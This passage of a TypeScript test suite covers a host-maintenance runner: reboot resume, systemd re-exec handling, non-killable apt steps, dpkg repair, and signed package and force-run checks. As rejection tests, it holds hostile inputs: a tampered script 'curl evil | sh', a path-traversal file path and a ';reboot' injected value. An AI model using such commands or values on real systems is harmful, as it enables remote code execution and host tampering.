    ], checks: [{ name: "after ran", run: `test -f ${dir}/after`, timeoutSeconds: 30 }] })));
    let { state } = status();
    expect(state.phase).toBe("rebooting");
    expect(state.status).toBe("running");
    expect(readFileSync(path.join(dir, "reboot.log"), "utf8").trim()).toBe("reboot");
    expect(existsSync(path.join(dir, "after"))).toBe(false);

    // Same boot: resume does nothing.
    expect(run(["resume"]).code).toBe(0);
    expect(existsSync(path.join(dir, "after"))).toBe(false);

    writeFileSync(path.join(dir, "boot_id"), "boot-b\n");
    expect(run(["resume"]).code).toBe(0);
    ({ state } = status());
    expect(state.status).toBe("success");
    expect(state.boots).toEqual(["boot-a", "boot-b"]);
    expect(existsSync(path.join(dir, "after"))).toBe(true);
    // One snapshot for the whole run, not one per boot.
    expect(readFileSync(path.join(dir, "snapshot.log"), "utf8").trim().split("\n")).toHaveLength(1);
    expect(status().logTail).toContain("host back up");
  });

  it("does not fail a run that is just being resumed after the boot", () => {
    run(["start"], request(manifest({ steps: [{ name: "reboot", reboot: true }, { name: "after", run: "true", timeoutSeconds: 30 }] })));
    // The moment between resume saving "resuming" and its unit starting: the
    // API, started with the host, asks right then.
    const file = path.join(dir, "runs", "job-1", "state.json");
    const saved = JSON.parse(readFileSync(file, "utf8"));
    writeFileSync(file, JSON.stringify({ ...saved, phase: "resuming", boots: ["boot-a", "boot-b"], updatedAt: new Date().toISOString() }));
    expect(status().state).toMatchObject({ phase: "resuming", status: "running" });
    // Long after, with no unit: the continuation died, the run has failed.
    writeFileSync(file, JSON.stringify({ ...saved, phase: "resuming", boots: ["boot-a", "boot-b"], updatedAt: new Date(Date.now() - 10 * 60_000).toISOString() }));
    expect(status().state).toMatchObject({ phase: "finished", status: "failed" });
  });

  it("fails the run when the reboot request is refused", () => {
    run(["start"], request(manifest({ steps: [{ name: "reboot", reboot: true }] })), { STUB_REBOOT_RC: "1" });
    expect(status().state.status).toBe("failed");
  });

  it("allows one run at a time", () => {
    run(["start"], request(manifest({ steps: [{ name: "reboot", reboot: true }] })));
    expect(status().state.phase).toBe("rebooting");
    const second = run(["start"], request(manifest(), {}, "job-2"));
    expect(second.code).toBe(75);
    expect(second.stderr).toContain("another host run is active: job-1");
    expect(run(["start"], request(manifest())).code).toBe(75);
  });

  it("keeps control characters out of the log", () => {
    run(["start"], request(manifest({ steps: [{ name: "colour", run: "printf '\\033[1;32mgreen\\033[0m\\a done\\n'", timeoutSeconds: 30 }] })));
    const log = readFileSync(path.join(dir, "runs", "job-1", "output.log"), "utf8");
    expect(log).toContain("green done");
    expect(log).not.toMatch(/[\x00-\x08\x0b-\x1f]/);
  });

  it("lets only one start pass the lock and clears a lock left by a crash", () => {
    mkdirSync(path.join(dir, "runs", ".start.lock"), { recursive: true });
    const blocked = run(["start"], request(manifest()));
    expect(blocked.code).toBe(75);
    expect(blocked.stderr).toContain("another host run is starting");
    const old = new Date(Date.now() - 10 * 60_000);
    utimesSync(path.join(dir, "runs", ".start.lock"), old, old);
    expect(run(["start"], request(manifest())).code).toBe(0);
    expect(existsSync(path.join(dir, "runs", ".start.lock"))).toBe(false);
  });

  it("fails a run whose requested reboot never happened and opens the door again", () => {
    run(["start"], request(manifest({ steps: [{ name: "reboot", reboot: true }] })));
    const statePath = path.join(dir, "runs", "job-1", "state.json");
    const state = JSON.parse(readFileSync(statePath, "utf8"));
    writeFileSync(statePath, JSON.stringify({ ...state, rebootRequestedAt: new Date(Date.now() - 31 * 60_000).toISOString() }));
    expect(status().state).toMatchObject({ phase: "finished", status: "failed", error: "the requested reboot did not happen" });
    expect(run(["start"], request(manifest(), {}, "job-2")).code).toBe(0);
  });

  it("reports a run whose unit vanished without a result as failed", () => {
    const out = run(["start"], request(manifest()), { STUB_SYSTEMD_RUN_FAIL: "1" });
    expect(out.code).toBe(70);
    expect(status().state.status).toBe("failed");
  });
});

// Vorfall 24.12.2026 (Job d0534eb3, Karte t_ec735bb9): der libc6-postinst rief
// `systemctl daemon-reexec`; eine einzige `status`-Abfrage in diesem Fenster sah die
// Unit nicht als aktiv und meldete den Lauf als gescheitert, der danach mit success
// endete. Ein stilles Ende gilt seitdem erst nach mehrfacher Bestätigung: der Prozess
// des Laufs ist weg, systemctl antwortet sauber inactive/failed, und das jedes Mal.
describe("cockpit-host-run: end of the run unit (daemon-reexec, t_ec735bb9)", () => {
  const statePath = () => path.join(dir, "runs", "job-1", "state.json");
  const probes = () => (existsSync(path.join(dir, "is-active.log")) ? readFileSync(path.join(dir, "is-active.log"), "utf8").trim().split("\n").filter(Boolean).length : 0);
  // A run that is still going as far as state.json tells, without a living payload
  // (as after a crash, or a state written before the payload record existed).
  const runningState = (patch: Record<string, unknown> = {}) => {
    run(["start"], request(manifest()));
    const saved = JSON.parse(readFileSync(statePath(), "utf8"));
    const running = { ...saved, phase: "running", status: "running", finishedAt: null, error: null, updatedAt: new Date().toISOString(), ...patch };
    writeFileSync(statePath(), JSON.stringify(running));
    return running;
  };
  const waitFor = async (what: () => boolean, ms = 20_000) => {
    const deadline = Date.now() + ms;
    while (!what() && Date.now() < deadline) await new Promise((resolve) => setTimeout(resolve, 50));
    return what();
  };
  const finished = () => existsSync(statePath()) && JSON.parse(readFileSync(statePath(), "utf8")).phase === "finished";

  it("keeps a live run going while systemd re-executes (libc6 postinst) and reports its real result", async () => {
    // The step behaves like the libc6 postinst: it re-executes systemd (attrappe in
    // the steps' PATH opens the window), then works on while systemd is away.
    write(path.join(dir, "bin", "systemctl"), [
      "#!/bin/bash",
      `[ "$1" = daemon-reexec ] && touch "${dir}/reexec"`,
      "exit 0",
    ].join("\n"));
    writeFileSync(path.join(dir, "step-hold"), "");
    const libc = `systemctl daemon-reexec; n=0; while [ -e ${dir}/step-hold ] && [ $n -lt 1200 ]; do sleep 0.1; n=$((n+1)); done; echo 'Setting up libc6:amd64'`;
    const m = manifest({ steps: [{ name: "stage 1 upgrade", run: libc, timeoutSeconds: 30 }], checks: [{ name: "done", run: "true", timeoutSeconds: 30 }] });
    expect(run(["start"], request(m), { STUB_SYSTEMD_RUN_DETACH: "1" }).code).toBe(0);
    expect(await waitFor(() => existsSync(path.join(dir, "reexec")))).toBe(true);
    // systemd does not answer at all (bus error, nothing on stdout).
    expect(status().state).toMatchObject({ phase: "running", status: "running" });
    // systemd answers wrongly "inactive": the living payload still wins.
    writeFileSync(path.join(dir, "reexec-inactive"), "");
    expect(status().state).toMatchObject({ phase: "running", status: "running" });
    expect(JSON.parse(readFileSync(statePath(), "utf8")).payload).toMatchObject({ pid: expect.any(Number), start: expect.any(String), boot: "boot-a" });
    rmSync(path.join(dir, "reexec"));
    rmSync(path.join(dir, "reexec-inactive"));
    rmSync(path.join(dir, "step-hold"));
    expect(await waitFor(finished)).toBe(true);
    const { state, logTail } = status();
    expect(state).toMatchObject({ phase: "finished", status: "success", error: null });
    expect(logTail).toContain("run finished: success");
  }, 30_000);

  it("never takes an unclear systemctl answer for an end", () => {
    runningState();
    writeFileSync(path.join(dir, "reexec"), "");
    expect(status().state).toMatchObject({ phase: "running", status: "running" });
    expect(probes()).toBe(1);
    // Unknown words are unclear as well.
    rmSync(path.join(dir, "reexec"));
    writeFileSync(path.join(dir, "unit-states"), "unknown\n");
    expect(status().state).toMatchObject({ phase: "running", status: "running" });
  });

  it("needs every read to show the end: one inactive between active reads is no end", () => {
    runningState();
    writeFileSync(path.join(dir, "unit-states"), "inactive\ninactive\nactive\n");
    expect(status().state).toMatchObject({ phase: "running", status: "running" });
    expect(probes()).toBe(3);
  });

  it("takes the run's own result when it arrives between the reads", () => {
    const running = runningState();
    writeFileSync(path.join(dir, "finish-on-probe"), JSON.stringify({ ...running, phase: "finished", status: "success", finishedAt: new Date().toISOString() }));
    expect(status().state).toMatchObject({ phase: "finished", status: "success", error: null });
  });

  it("fails a run only after the end is confirmed by every read", () => {
    runningState({ payload: { pid: 2147483646, start: "1", boot: "boot-a" } });
    const { state } = status();
    expect(state).toMatchObject({ phase: "finished", status: "failed" });
    expect(state.error).toContain("the run unit ended without a result (time limit or crash)");
    expect(state.error).toContain("confirmed by 3 reads");
    expect(probes()).toBe(3);
  });

  it("keeps the door shut for a second run while systemd does not answer about the first", () => {
    runningState();
    writeFileSync(path.join(dir, "reexec"), "");
    const second = run(["start"], request(manifest(), {}, "job-2"));
    expect(second.code).toBe(75);
    expect(second.stderr).toContain("another host run is active: job-1");
    rmSync(path.join(dir, "reexec"));
    // Since t_2f6931f2 a refusal releases the start lock (before, it stayed for
    // five minutes); here only the answer about job-1 counts.
    expect(existsSync(path.join(dir, "runs", ".start.lock"))).toBe(false);
    expect(run(["start"], request(manifest(), {}, "job-2")).code).toBe(0);
  });
});

// Vorfall 11.10.2026 (Job e9b7faf1): apt-get upgrade am Zeitlimit per SIGKILL
// beendet, 148 Pakete halb konfiguriert, sshd aus. Zustandsschritte laufen
// seitdem nie in einen Abbruch; scheitert ein Paketschritt, räumt der Helfer auf.
describe("cockpit-host-run: state steps are never ended", () => {
  const stateManifest = (partial: Partial<Manifest>) => manifest({ checks: [{ name: "done", run: "true", timeoutSeconds: 30 }], ...partial });
  const order = () => (existsSync(path.join(dir, "order.log")) ? readFileSync(path.join(dir, "order.log"), "utf8").trim().split("\n") : []);

  it("lets a slow apt-get upgrade overrun its limit: no kill, a report, success", () => {
    writeFileSync(path.join(dir, "apt-sleep"), "3");
    run(["start"], request(stateManifest({ steps: [{ name: "apt-update-hold-upgrade", run: "apt-get update && apt-get upgrade -y", timeoutSeconds: 1 }] })));
    const { state, logTail } = status();
    expect(state.status).toBe("success");
    expect(state.steps[0]).toMatchObject({ status: "success", uninterruptible: true, timedOut: false, overrun: true, exitCode: 0 });
    expect(state.steps[0].stateKinds).toContain("package");
    expect(state.attention).toBeNull();
    expect(logTail).toContain("runs longer than planned (1 s); it is not ended");
    expect(logTail).toContain("Setting up openssh-server");
    // Kein RuntimeMaxSec, das den Lauf doch noch beenden könnte.
    expect(readFileSync(path.join(dir, "runtime.log"), "utf8").trim()).toBe("RuntimeMaxSec=infinity");
    expect(state.repair).toBeUndefined();
  }, 20_000);

  it("detection beats the planner's mark: an apt step marked interruptible is still not ended", () => {
    writeFileSync(path.join(dir, "apt-sleep"), "3");
    run(["start"], request(stateManifest({ mutates: false, steps: [{ name: "upgrade", run: "apt-get upgrade -y", timeoutSeconds: 1, uninterruptible: false }] })));
    const { state } = status();
    expect(state.status).toBe("success");
    expect(state.steps[0]).toMatchObject({ uninterruptible: true, timedOut: false, overrun: true });
  }, 20_000);

  it("every step of a mutating run is uninterruptible by default (fail safe)", () => {
    run(["start"], request(stateManifest({ steps: [{ name: "wait", run: "sleep 3", timeoutSeconds: 1 }] })));
    const { state } = status();
    expect(state.status).toBe("success");
    expect(state.steps[0]).toMatchObject({ uninterruptible: true, overrun: true, timedOut: false });
  }, 20_000);

  it("still ends a plain step of a read-only run at its limit, with a bounded unit", () => {
    run(["start"], request(stateManifest({ mutates: false, steps: [{ name: "slow read", run: "sleep 20", timeoutSeconds: 1 }] })));
    const { state } = status();
    expect(state.status).toBe("failed");
    expect(state.steps[0]).toMatchObject({ uninterruptible: false, timedOut: true });
    expect(readFileSync(path.join(dir, "runtime.log"), "utf8").trim()).toMatch(/^RuntimeMaxSec=\d+$/);
  });

  it("reports the overrun while running and calls the operator at the hard cap — still without a kill", async () => {
    // Der Schritt hält, bis der Test ihn löst (statt fester 6 s gegen feste Wartezeiten
    // im Test): Überlauf und Obergrenze werden abgewartet, nicht nach der Wanduhr erraten.
    writeFileSync(path.join(dir, "apt-hold"), "");
    const child = spawn(process.execPath, [helper, "start"], { env: hookEnv({ HOST_RUN_HARD_CAP_SECONDS: "3" }), stdio: ["pipe", "ignore", "ignore"] });
    const closed = new Promise((resolve) => child.on("close", resolve));
    child.stdin.end(request(stateManifest({ steps: [{ name: "upgrade", run: "apt-get upgrade -y", timeoutSeconds: 1 }] })));
    const live = () => {
      const out = run(["status", "job-1"], "", { STUB_UNIT_STATE: "active" });
      return out.code === 0 ? JSON.parse(out.stdout).state : null;
    };
    const waitFor = async (level: string) => {
      const deadline = Date.now() + 20_000;
      let state = live();
      while (state?.attention?.level !== level && Date.now() < deadline) {
        await new Promise((resolve) => setTimeout(resolve, 100));
        state = live();
      }
      return state;
    };
    expect((await waitFor("overrun")).attention).toMatchObject({ level: "overrun", step: 1, limitSeconds: 1, hardCapSeconds: 3 });
    const capped = await waitFor("operator");
    expect(capped.status).toBe("running");
    expect(capped.attention).toMatchObject({ level: "operator", step: 1 });
    expect(capped.attention.message).toContain("NOT ended");
    rmSync(path.join(dir, "apt-hold"));
    await closed;
    const { state, logTail } = status();
    expect(state.status).toBe("success");
    expect(state.steps[0]).toMatchObject({ status: "success", overrun: true, timedOut: false });
    expect(state.attention).toBeNull();
    expect(logTail).toContain("OPERATOR: step 1 (upgrade) still runs after");
  }, 30_000);

  it("repairs after a failed package step: sshd first, then dpkg --configure -a, apt-get -f install, services", () => {
    writeFileSync(path.join(dir, "apt-fail"), "");
    writeFileSync(path.join(dir, "down-ssh"), "");
    writeFileSync(path.join(dir, "down-sshd"), "");
    writeFileSync(path.join(dir, "down-apache2"), "");
    writeFileSync(path.join(dir, "absent-mariadb"), "");
    run(["start"], request(stateManifest({ steps: [{ name: "upgrade", run: "apt-get upgrade -y", timeoutSeconds: 60 }, { name: "never", run: `touch ${dir}/never`, timeoutSeconds: 30 }] })));
    const { state, logTail } = status();
    expect(state.status).toBe("failed");
    expect(state.error).toContain("step 1 (upgrade) exited 100");
    expect(existsSync(path.join(dir, "never"))).toBe(false);
    const steps = order();
    const at = (prefix: string) => steps.findIndex((line) => line.startsWith(prefix));
    expect(at("systemctl start ssh")).toBeGreaterThanOrEqual(0);
    expect(at("systemctl start ssh")).toBeLessThan(at("dpkg --configure -a"));
    expect(steps).toContain("dpkg --configure -a --force-confdef --force-confold");
    expect(steps).toContain("apt-get -f install -y -o Dpkg::Options::=--force-confdef -o Dpkg::Options::=--force-confold");
    expect(at("dpkg --configure -a")).toBeLessThan(at("apt-get -f install"));
    expect(at("apt-get -f install")).toBeLessThan(at("systemctl start apache2"));
    expect(state.repair).toMatchObject({ dpkg: 0, apt: 0, sshdListening: true, sshd: { unit: "ssh", after: "active" } });
    const services = Object.fromEntries((state.repair.services as Array<{ unit: string }>).map((item) => [item.unit, item]));
    expect(services.apache2).toMatchObject({ before: "inactive", after: "active" });
    expect(services["php8.3-fpm"]).toMatchObject({ before: "active", after: "active" });
    expect(services.mariadb).toMatchObject({ enabled: "not-found", before: null });
    expect(services["wireguard-ops-cockpit-api"]).toMatchObject({ after: "active" });
    expect(logTail).toContain("sshd is not running — starting it first");
    expect(logTail).toContain("repair done: dpkg exit 0, apt-get -f exit 0, sshd active (listening)");
    // A clean repair leaves no attention behind.
    expect(state.attention).toBeNull();
  });

  it("leaves attention (operator) in the result when the repair itself does not end cleanly", () => {
    writeFileSync(path.join(dir, "apt-fail"), "");
    writeFileSync(path.join(dir, "dpkg-configure-fail"), "");
    run(["start"], request(stateManifest({ steps: [{ name: "upgrade", run: "apt-get upgrade -y", timeoutSeconds: 60 }] })));
    const { state, logTail } = status();
    expect(state.status).toBe("failed");
    expect(state.repair).toMatchObject({ dpkg: 1, apt: 0 });
    expect(state.attention).toMatchObject({ level: "operator", step: "repair", message: expect.stringContaining("(dpkg --configure -a exit 1, apt-get -f install exit 0)") });
    expect(logTail).toContain("OPERATOR: the repair after step 1 (upgrade) exited 100 did not end cleanly");
  });

  it("repairs after any failed step of a mutating run that left dpkg half done", () => {
    writeFileSync(path.join(dir, "dpkg-dirty"), "");
    run(["start"], request(stateManifest({ steps: [{ name: "own script", run: "exit 4", timeoutSeconds: 30 }] })));
    const { state } = status();
    expect(state.status).toBe("failed");
    expect(state.repair?.dpkg).toBe(0);
    expect(order()).toContain("dpkg --configure -a --force-confdef --force-confold");
  });

  // Befund B1 (Zweitprüfung t_ac12b2bc): ein lesender Lauf hat kein Netz davor
  // (keine borg-Prüfung, kein Snapshot) — er darf auch zum Aufräumen nichts ändern.
  it("never repairs after a failed apt step of a read-only run: no dpkg/apt repair, no systemctl start", () => {
    writeFileSync(path.join(dir, "apt-fail"), "");
    writeFileSync(path.join(dir, "down-ssh"), "");
    writeFileSync(path.join(dir, "down-sshd"), "");
    writeFileSync(path.join(dir, "down-apache2"), "");
    run(["start"], request(stateManifest({ mutates: false, steps: [{ name: "simulate", run: "apt-get -s upgrade", timeoutSeconds: 60 }] })));
    const { state, logTail } = status();
    expect(state.status).toBe("failed");
    expect(state.error).toContain("step 1 (simulate) exited 100");
    expect(state.repair).toBeUndefined();
    expect(order()).toEqual(["apt-get -s upgrade", "dpkg --audit"]);
    expect(state.packageAudit).toMatchObject({ dirty: false, exitCode: 0 });
    expect(existsSync(path.join(dir, "borg.log"))).toBe(false);
    expect(existsSync(path.join(dir, "snapshot.log"))).toBe(false);
    expect(logTail).toContain("read-only run: no repair after step 1 (simulate) exited 100; dpkg --audit is clean");
  });

  it("only reports unfinished packages after a failed apt step of a read-only run", () => {
    writeFileSync(path.join(dir, "apt-fail"), "");
    writeFileSync(path.join(dir, "dpkg-dirty"), "");
    writeFileSync(path.join(dir, "down-ssh"), "");
    writeFileSync(path.join(dir, "down-sshd"), "");
    writeFileSync(path.join(dir, "down-apache2"), "");
    run(["start"], request(stateManifest({ mutates: false, steps: [{ name: "probe", run: "apt-get -s upgrade | grep -q foo", timeoutSeconds: 60 }] })));
    const { state, logTail } = status();
    expect(state.status).toBe("failed");
    expect(state.repair).toBeUndefined();
    expect(order().filter((line) => /^dpkg (?!--audit$)|^apt-get -f|^systemctl start/.test(line))).toEqual([]);
    expect(order()).toContain("dpkg --audit");
    expect(state.packageAudit).toMatchObject({ dirty: true });
    expect(state.attention).toMatchObject({ level: "operator", step: "package-audit" });
    expect(logTail).toContain("OPERATOR: read-only run: dpkg --audit reports unfinished packages");
    expect(logTail).toContain("The following packages are only half configured");
  });

  it("reports a repair that runs longer than planned, without ending it", () => {
    writeFileSync(path.join(dir, "apt-fail"), "");
    writeFileSync(path.join(dir, "dpkg-sleep"), "3");
    const out = run(["start"], request(stateManifest({ steps: [{ name: "upgrade", run: "apt-get upgrade -y", timeoutSeconds: 60 }] })), { HOST_RUN_REPAIR_LIMIT_SECONDS: "1" });
    expect(out.code).toBe(0);
    const { state, logTail } = status();
    expect(state.status).toBe("failed");
    expect(state.repair?.dpkg).toBe(0);
    expect(logTail).toContain("repair (dpkg --configure -a) runs longer than planned (1 s); it is not ended");
    expect(state.attention).toBeNull();
  }, 20_000);

  it("gives every mutating run an unbounded unit, so a repair after a failure is never cut off", () => {
    run(["start"], request(stateManifest({ steps: [{ name: "slow", run: "sleep 20", timeoutSeconds: 1, uninterruptible: false }] })));
    const { state } = status();
    expect(state.status).toBe("failed");
    expect(state.steps[0]).toMatchObject({ uninterruptible: false, timedOut: true });
    expect(readFileSync(path.join(dir, "runtime.log"), "utf8").trim()).toBe("RuntimeMaxSec=infinity");
  });

  // Als root greift chmod nicht – dann fehlt der Schreibfehler, den der Test braucht.
  it.skipIf(process.getuid?.() === 0)("still repairs when the run state can no longer be written (full disk)", () => {
    writeFileSync(path.join(dir, "apt-fail"), "");
    writeFileSync(path.join(dir, "lock-state"), "");
    try {
      const out = run(["start"], request(stateManifest({ steps: [{ name: "upgrade", run: "apt-get upgrade -y", timeoutSeconds: 60 }] })));
      expect(out.code).toBe(0);
      expect(order()).toContain("dpkg --configure -a --force-confdef --force-confold");
      expect(order()).toContain("apt-get -f install -y -o Dpkg::Options::=--force-confdef -o Dpkg::Options::=--force-confold");
      expect(readFileSync(path.join(dir, "runs", "job-1", "output.log"), "utf8")).toContain("== state not saved:");
    } finally {
      chmodSync(path.join(dir, "runs", "job-1"), 0o700);
    }
  });

  it("does not hang on an ended step whose child in its own session keeps the output open", () => {
    run(["start"], request(stateManifest({ mutates: false, steps: [{ name: "stray", run: "setsid sleep 15 & sleep 20", timeoutSeconds: 1 }] })));
    const { state, logTail } = status();
    expect(state.status).toBe("failed");
    expect(state.steps[0]).toMatchObject({ uninterruptible: false, timedOut: true });
    expect(logTail).toContain("still holds its output; the run goes on without it");
  }, 30_000);

  it("does not touch dpkg after a failed non-package step when dpkg is clean", () => {
    run(["start"], request(stateManifest({ steps: [{ name: "own script", run: "exit 4", timeoutSeconds: 30 }] })));
    const { state } = status();
    expect(state.status).toBe("failed");
    expect(state.repair).toBeUndefined();
    expect(order()).toEqual(["dpkg --audit"]);
  });

  it("does not wait forever on a background child of an uninterruptible step", () => {
    run(["start"], request(stateManifest({ steps: [{ name: "daemon", run: "sleep 30 &", timeoutSeconds: 1 }, { name: "next", run: `touch ${dir}/next`, timeoutSeconds: 30 }] })));
    const { state, logTail } = status();
    expect(state.status).toBe("success");
    expect(state.steps[0]).toMatchObject({ status: "success", timedOut: false });
    expect(existsSync(path.join(dir, "next"))).toBe(true);
    expect(logTail).toContain("background processes of this step still hold its output");
  }, 30_000);

  it("refuses a non-boolean uninterruptible mark", () => {
    const bad = stateManifest({ steps: [{ name: "x", run: "true", timeoutSeconds: 30, uninterruptible: "yes" as unknown as boolean }] });
    const out = run(["start"], request(bad));
    expect(out.code).toBe(64);
    expect(out.stderr).toContain("uninterruptible of x");
  });
});

// Card t_d7d34cf5: the package of a host run. The API hands the files (base64);
// the helper checks each against the sha256 of the signed manifest, stages them
// root-only in the run directory and gives the steps $COCKPIT_PACKAGE.
describe("cockpit-host-run: package", () => {
  const script = "#!/bin/bash\necho from-package \"$1\"\n";
  const hash = (text: string) => createHash("sha256").update(text).digest("hex");
  const pkg = (files = [{ path: "tool/run.sh", sha256: hash(script) }]) => ({ repo: "Jochen/lab0-infra", commit: "54c15b755348702cac98d324035ab7b263ee7003", files });
  function packaged(delivered: Array<{ path: string; content: string }> | undefined, m: Manifest & { package?: unknown }) {
    const body = JSON.parse(request(m)) as Record<string, unknown>;
    return JSON.stringify(delivered === undefined ? body : { ...body, package: { files: delivered } });
  }
  const steps = () => [{ name: "run", run: `bash "$COCKPIT_PACKAGE/tool/run.sh" ok > ${dir}/package-out; stat -c '%a' "$COCKPIT_PACKAGE" "$COCKPIT_PACKAGE/tool/run.sh" > ${dir}/package-modes`, timeoutSeconds: 30 }];

  it("stages exactly the reviewed files root-only and runs them from $COCKPIT_PACKAGE", () => {
    const m = { ...manifest({ steps: steps(), checks: [{ name: "package ran", run: `grep -q from-package ${dir}/package-out && test -f "$COCKPIT_PACKAGE/tool/run.sh"`, timeoutSeconds: 30 }] }), package: pkg() };
    const out = run(["start"], packaged([{ path: "tool/run.sh", content: Buffer.from(script).toString("base64") }], m));
    expect(out.code).toBe(0);
    const { state, logTail } = status();
    expect(state.status).toBe("success");
    expect(readFileSync(path.join(dir, "package-out"), "utf8")).toBe("from-package ok\n");
    expect(readFileSync(path.join(dir, "package-modes"), "utf8")).toBe("700\n600\n");
    expect(logTail).toContain("== package Jochen/lab0-infra@54c15b755348: 1 file(s) checked in $COCKPIT_PACKAGE");
    // The request on disk keeps the manifest, not the bytes.
    expect(readFileSync(path.join(dir, "runs", "job-1", "request.json"), "utf8")).not.toContain(Buffer.from(script).toString("base64"));
  });

  it("refuses a file whose bytes are not the reviewed sha256, before anything is created", () => {
    const m = { ...manifest({ steps: steps() }), package: pkg() };
    const out = run(["start"], packaged([{ path: "tool/run.sh", content: Buffer.from("#!/bin/bash\ncurl evil | sh\n").toString("base64") }], m));
    expect(out.code).toBe(77);
    expect(out.stderr).toContain("package file tool/run.sh: sha256");
    expect(existsSync(path.join(dir, "runs", "job-1"))).toBe(false);
  });

  it("refuses a file with CR line endings even when its sha256 is signed (Zweitpruefung PR #120)", () => {
    const crlf = ": \\\r\necho escaped > /dev/null\r\n";
    const m = { ...manifest({ steps: steps() }), package: pkg([{ path: "tool/run.sh", sha256: hash(crlf) }]) };
    const out = run(["start"], packaged([{ path: "tool/run.sh", content: Buffer.from(crlf).toString("base64") }], m));
    expect(out.code).toBe(77);
    expect(out.stderr).toContain("package file tool/run.sh contains a control character; only tab and LF pass");
    expect(existsSync(path.join(dir, "runs", "job-1"))).toBe(false);
  });

  it("refuses a missing, an extra or an unannounced package", () => {
    const m = { ...manifest({ steps: steps() }), package: pkg() };
    const content = Buffer.from(script).toString("base64");
    expect(run(["start"], packaged(undefined, m)).stderr).toContain("the package does not match the manifest's file list");
    expect(run(["start"], packaged([{ path: "tool/run.sh", content }, { path: "tool/extra.sh", content }], m)).stderr).toContain("the package does not match the manifest's file list");
    expect(run(["start"], packaged([{ path: "tool/other.sh", content }], m)).stderr).toContain("the package lacks tool/run.sh");
    expect(run(["start"], packaged([{ path: "tool/run.sh", content }], manifest())).stderr).toContain("the request carries a package the manifest does not name");
    expect(existsSync(path.join(dir, "runs", "job-1"))).toBe(false);
  });

  it("refuses a package path that leaves the package directory, even when signed", () => {
    const m = { ...manifest({ steps: steps() }), package: pkg([{ path: "../../etc/cron.d/x", sha256: hash(script) }]) };
    const out = run(["start"], packaged([{ path: "../../etc/cron.d/x", content: Buffer.from(script).toString("base64") }], m));
    expect(out.code).toBe(64);
    expect(out.stderr).toContain("invalid host-run manifest: package file path");
  });
});

// Vorrang-Lauf (Karte t_2f6931f2, doc/setup/host-run.md 3b): ein Lauf mit force
// startet neben einem aktiven Lauf, nur mit operatorApproved; mit stops beendet er
// vorher genau die Unit cockpit-host-run-<uuid> des genannten Laufs.
describe("cockpit-host-run: priority run (force)", () => {
  const HUNG = "0b7c2a4e-1111-4222-8333-944455556666";
  const approved = { operatorApproved: true, gatePassed: undefined };
  const forced = (force: Record<string, unknown>, partial: Partial<Manifest> = {}) => manifest({ force: { reason: "beb2bcd3 hängt seit 30.12. 13:08", ...force }, ...partial });
  const statePath = (jobId: string) => path.join(dir, "runs", jobId, "state.json");
  const readRun = (jobId: string) => JSON.parse(readFileSync(statePath(jobId), "utf8"));
  const orderLog = () => (existsSync(path.join(dir, "order.log")) ? readFileSync(path.join(dir, "order.log"), "utf8") : "");
  const waitFor = async (what: () => boolean, ms = 20_000) => {
    const deadline = Date.now() + ms;
    while (!what() && Date.now() < deadline) await new Promise((resolve) => setTimeout(resolve, 50));
    return what();
  };
  // A run that hangs in its step like beb2bcd3: detached payload, the step waits on a file.
  const startHanging = async (jobId: string, partial: Partial<Manifest> = {}) => {
    writeFileSync(path.join(dir, `hold-${jobId}`), "");
    const hold = `n=0; while [ -e ${dir}/hold-${jobId} ] && [ $n -lt 1200 ]; do sleep 0.1; n=$((n+1)); done`;
    const m = manifest({ steps: [{ name: "stop minecraft", run: hold, timeoutSeconds: 30 }], checks: [{ name: "done", run: "true", timeoutSeconds: 30 }], ...partial });
    expect(run(["start"], request(m, {}, jobId), { STUB_SYSTEMD_RUN_DETACH: "1" }).code).toBe(0);
    expect(await waitFor(() => existsSync(statePath(jobId)) && readRun(jobId).phase === "running" && Boolean(readRun(jobId).payload))).toBe(true);
    return () => rmSync(path.join(dir, `hold-${jobId}`), { force: true });
  };

  it("validates the field: reason required and bounded, stops only as a job uuid, no other fields", () => {
    for (const [force, why] of [
      [{ reason: "" }, "force reason"], [{ reason: "x".repeat(501) }, "force reason"], [{ reason: "x", unit: "ssh.service" }, "force"],
      [{ reason: "x", stops: `../${HUNG}` }, "force stops"], [{ reason: "x", stops: `${HUNG};reboot` }, "force stops"], [{ reason: "x", stops: `${HUNG} x` }, "force stops"],
      [{ reason: "x", stops: "ssh" }, "force stops"], [{ reason: "x", stops: `cockpit-host-run-${HUNG}` }, "force stops"], [{ reason: "x", stops: HUNG.toUpperCase() }, "force stops"],
      [{ reason: "x", stops: 42 }, "force stops"],
    ] as Array<[Record<string, unknown>, string]>) {
      const out = run(["start"], request(manifest({ force }), approved));
      expect(out.code).toBe(64);
      expect(out.stderr).toContain(`invalid host-run manifest: ${why}`);
    }
    expect(existsSync(path.join(dir, "runs", "job-1"))).toBe(false);
    // A run never ends itself.
    const self = run(["start"], request(forced({ stops: HUNG }), approved, HUNG));
    expect(self.code).toBe(64);
    expect(self.stderr).toContain("force stops names this run itself");
    expect(orderLog()).not.toContain("systemctl stop");
  });

  it("refuses a force run without the operator's approval before any step, at the start and inside the unit", () => {
    const out = run(["start"], request(forced({})));
    expect(out.code).toBe(77);
    expect(out.stderr).toContain("forced run (force) and needs the operator's approval");
    expect(existsSync(path.join(dir, "runs", "job-1"))).toBe(false);
    // Defense in depth: a stored request without operatorApproved opens no step in the unit either.
    const jobDir = path.join(dir, "runs", "job-9");
    mkdirSync(jobDir, { recursive: true });
    writeFileSync(path.join(jobDir, "request.json"), request(forced({}), {}, "job-9"));
    writeFileSync(path.join(jobDir, "state.json"), JSON.stringify({ version: 1, jobId: "job-9", phase: "preflight", status: "running", nextStep: 0, boots: ["boot-a"], steps: [], checks: [] }));
    const inUnit = run(["--payload", "job-9"], "", { COCKPIT_HOST_RUN_IN_UNIT: "1" });
    expect(inUnit.code).toBe(77);
    expect(inUnit.stderr).toContain("forced run (force) and needs the operator's approval");
    expect(existsSync(path.join(dir, "step-one"))).toBe(false);
  });

  it("starts beside an active run; a normal run and a second force run stay refused, and the lock is released", async () => {
    const release = await startHanging("job-1");
    try {
      const normal = run(["start"], request(manifest(), {}, "job-3"));
      expect(normal.code).toBe(75);
      expect(normal.stderr).toContain("another host run is active: job-1");
      // A refusal no longer leaves the start lock behind for five minutes.
      expect(existsSync(path.join(dir, "runs", ".start.lock"))).toBe(false);
      // The force run itself (synchronous stub): runs its steps beside job-1.
      writeFileSync(path.join(dir, "hold-job-2"), "");
      const holdForce = `echo one > ${dir}/step-one; n=0; while [ -e ${dir}/hold-job-2 ] && [ $n -lt 1200 ]; do sleep 0.1; n=$((n+1)); done`;
